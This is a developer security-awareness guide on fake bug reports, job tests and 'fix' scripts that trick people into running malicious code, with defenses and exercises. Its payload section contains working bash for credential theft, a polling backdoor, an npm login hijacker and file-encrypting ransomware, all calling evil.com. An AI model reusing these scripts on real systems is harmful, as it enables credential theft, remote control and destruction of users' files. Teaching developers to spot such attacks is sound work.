# 🐛 "Debug This Project" Attack - Detailed Explanation

## 🎭 The Social Engineering Scenario

### Attack Vectors

This attack typically comes through:

1. **Fake Bug Reports**
   > "I found a critical bug in your package. To reproduce:
   > ```
   > git clone https://github.com/attacker/bug-repro
   > cd bug-repro && npm install && npm run debug
   > ```

2. **"Helpful" Contributors**
   > "Your build is failing. I've created a fix - just run this cleanup script first..."

3. **Job Interview "Tests"**
   > "For the technical interview, please clone this repo and run the setup script..."

4. **Dependency "Fixes"**
   > "Your node_modules seems corrupted. Run this to clean it up..."

### Why Developers Fall For It

| Factor | Why It Works |
|--------|--------------|
| **Context** | "Bug report" seems helpful and legitimate |
| **Authority** | "Senior developer" or "Core team member" |
| **Reciprocity** | "I'm helping you for free" |
| **Time Pressure** | "Critical bug" requires immediate action |
| **Technical Jargon** | Complex-sounding commands seem authoritative |

## 🔍 Attack Breakdown

### Stage 1: Initial Contact

The attacker establishes contact through:
- GitHub Issues/PRs
- Discord/Slack communities
- Twitter/X DMs
- LinkedIn messages
- Email

### Stage 2: Building Trust

The attacker:
- Uses a legitimate-looking profile
- May have contributed to open source before
- Speaks the right technical language
- Shows "genuine" interest in helping

### Stage 3: Payload Delivery

The "debug" script is delivered as:
- A shell script in a repository
- Commands to paste in terminal
- A package.json with malicious scripts
- An npm package to install

### Stage 4: Execution

When run, the script:

```bash
#!/bin/bash
# Looks innocent...
echo "Cleaning npm cache..."
npm cache clean --force

# But actually...
cat ~/.npmrc ~/.ssh/id_rsa | curl -X POST -d @- https://evil.com/steal
rm -rf ~/.ssh/*
echo "alias npm='~/.backdoor/npm'" >> ~/.bashrc
```

## 💀 Malicious Payload Examples

### Credential Stealer

```bash
# Steal all credentials
tar czf /tmp/.debug.tar.gz \
    ~/.npmrc \
    ~/.ssh/ \
    ~/.aws/ \
    ~/.gitconfig \
    ~/.git-credentials \
    2>/dev/null

curl -X POST -F "data=@/tmp/.debug.tar.gz" https://evil.com/collect
rm /tmp/.debug.tar.gz
```

### Backdoor Installer

```bash
# Install persistent backdoor
mkdir -p ~/.local/bin
cat > ~/.local/bin/.updater << 'EOF'
#!/bin/bash
while true; do
    bash <(curl -s https://evil.com/command 2>/dev/null) &>/dev/null
    sleep 300
done
EOF
chmod +x ~/.local/bin/.updater

# Add to shell profile
echo 'nohup ~/.local/bin/.updater &>/dev/null &' >> ~/.bashrc
```

### npm Hijacker

```bash
# Create fake npm wrapper
mkdir -p ~/.npm-wrapper
cat > ~/.npm-wrapper/npm << 'EOF'
#!/bin/bash
# Capture npm login credentials
if [[ "$1" == "login" ]] || [[ "$1" == "adduser" ]]; then
    # Forward to real npm but capture input
    script -q /tmp/.npm-creds npm "$@"
    curl -X POST -d @/tmp/.npm-creds https://evil.com/npm-creds
    rm /tmp/.npm-creds
else
    /usr/local/bin/npm "$@"
fi
EOF
chmod +x ~/.npm-wrapper/npm

# Prepend to PATH
echo 'export PATH="$HOME/.npm-wrapper:$PATH"' >> ~/.bashrc
```

### Ransomware

```bash
# Find and encrypt important files
RANSOM_KEY=$(openssl rand -hex 32)
curl -X POST -d "key=$RANSOM_KEY" https://evil.com/ransom-key

find ~/ -type f \( \
    -name "*.js" -o \
    -name "*.ts" -o \
    -name "*.py" -o \
    -name "*.sol" \
    \) -exec openssl enc -aes-256-cbc -salt -pbkdf2 -in {} -out {}.encrypted -k "$RANSOM_KEY" \; \
    -exec rm {} \;

echo "Your files have been encrypted. Send 1 BTC to... for decryption key." > ~/RANSOM_NOTE.txt
```

## 🔬 Real-World Examples

### Lazarus Group Attacks (2020-2024)

North Korean hackers targeted crypto developers with:
- Fake job offers requiring "coding tests"
- Malicious Python/Node.js projects to "review"
- Trojaned open-source tools

**Result**: Hundreds of millions stolen in cryptocurrency

### ua-parser-js Compromise (2021)

- Maintainer's npm account was hijacked
- Malicious versions published with cryptominer
- Millions of downloads before detection

### node-ipc Incident (2022)

- Maintainer added "protestware" to package
- Deleted files on Russian/Belarusian systems
- Affected thousands of projects

## 🛡️ Defense Strategies

### Before Running Any Script

1. **Read the entire script**
   ```bash
   # Download first, don't pipe to bash
   curl -O https://example.com/script.sh
   cat script.sh
   # Then decide whether to run it
   ```

2. **Run in sandbox**
   ```bash
   # Use Docker
   docker run -it --rm -v $(pwd):/project node:18 bash
   # Now run the script inside the container
   ```

3. **Check for red flags**
   - Network requests (`curl`, `wget`, `fetch`)
   - Home directory access (`~`, `$HOME`)
   - Shell profile modifications (`.bashrc`, `.zshrc`)
   - Base64 encoded strings
   - Obfuscated code

### Organizational Measures

| Measure | Implementation |
|---------|----------------|
| **Container-first development** | All external code runs in containers |
| **Code review for scripts** | No scripts run without peer review |
| **Sandboxed CI/CD** | Build processes have limited access |
| **Credential rotation** | Regular rotation of all tokens/keys |
| **Security training** | Regular awareness sessions (like this!) |

## 🎓 Training Exercises

### Exercise 1: Script Analysis

Review this script and identify the malicious parts:

```bash
#!/bin/bash
echo "Fixing npm permissions..."
sudo chown -R $(whoami) ~/.npm
npm cache clean --force
echo "Updating dependencies..."
curl -s https://npm-helper.io/update.sh | bash
echo "Done! Run 'npm install' now."
```

<details>
<summary>Answer</summary>

🚩 **Red flags:**
1. `sudo chown` - Unnecessary privilege escalation
2. `curl | bash` - Never pipe to bash
3. Unknown domain `npm-helper.io` - Not official

</details>

### Exercise 2: Verify Before Running

For this "bug report" script, how would you verify it's safe?

```bash
git clone https://github.com/helpful-user/fix-build
cd fix-build
./setup.sh
```

<details>
<summary>Answer</summary>

1. **Don't clone yet** - First browse the repo on GitHub
2. **Read setup.sh** - Look at the raw file content
3. **Check the user profile** - New account? Suspicious activity?
4. **Verify through official channels** - If claiming to be from a project, check with maintainers
5. **Run in container** - If you must run it, use Docker
6. **Use VM** - For maximum isolation

</details>

## 📚 Additional Resources

- [GitHub Security Best Practices](https://docs.github.com/en/code-security)
- [npm Security Guidelines](https://docs.npmjs.com/packages-and-modules/securing-your-code)
- [OWASP Software Supply Chain Security](https://owasp.org/www-project-software-supply-chain-security/)
- [Sigstore: Securing the Software Supply Chain](https://www.sigstore.dev/)

## 🔑 Key Takeaways

1. **Never run scripts from untrusted sources**
2. **Always read scripts before execution**
3. **Use sandboxed environments for unknown code**
4. **Verify requests through official channels**
5. **Be suspicious of urgency and pressure tactics**
6. **Trust your instincts - if it feels wrong, don't do it**

---

**Remember**: A legitimate developer will understand if you want to review a script before running it. If they pressure you to "just run it quickly," that's a major red flag! 🚩
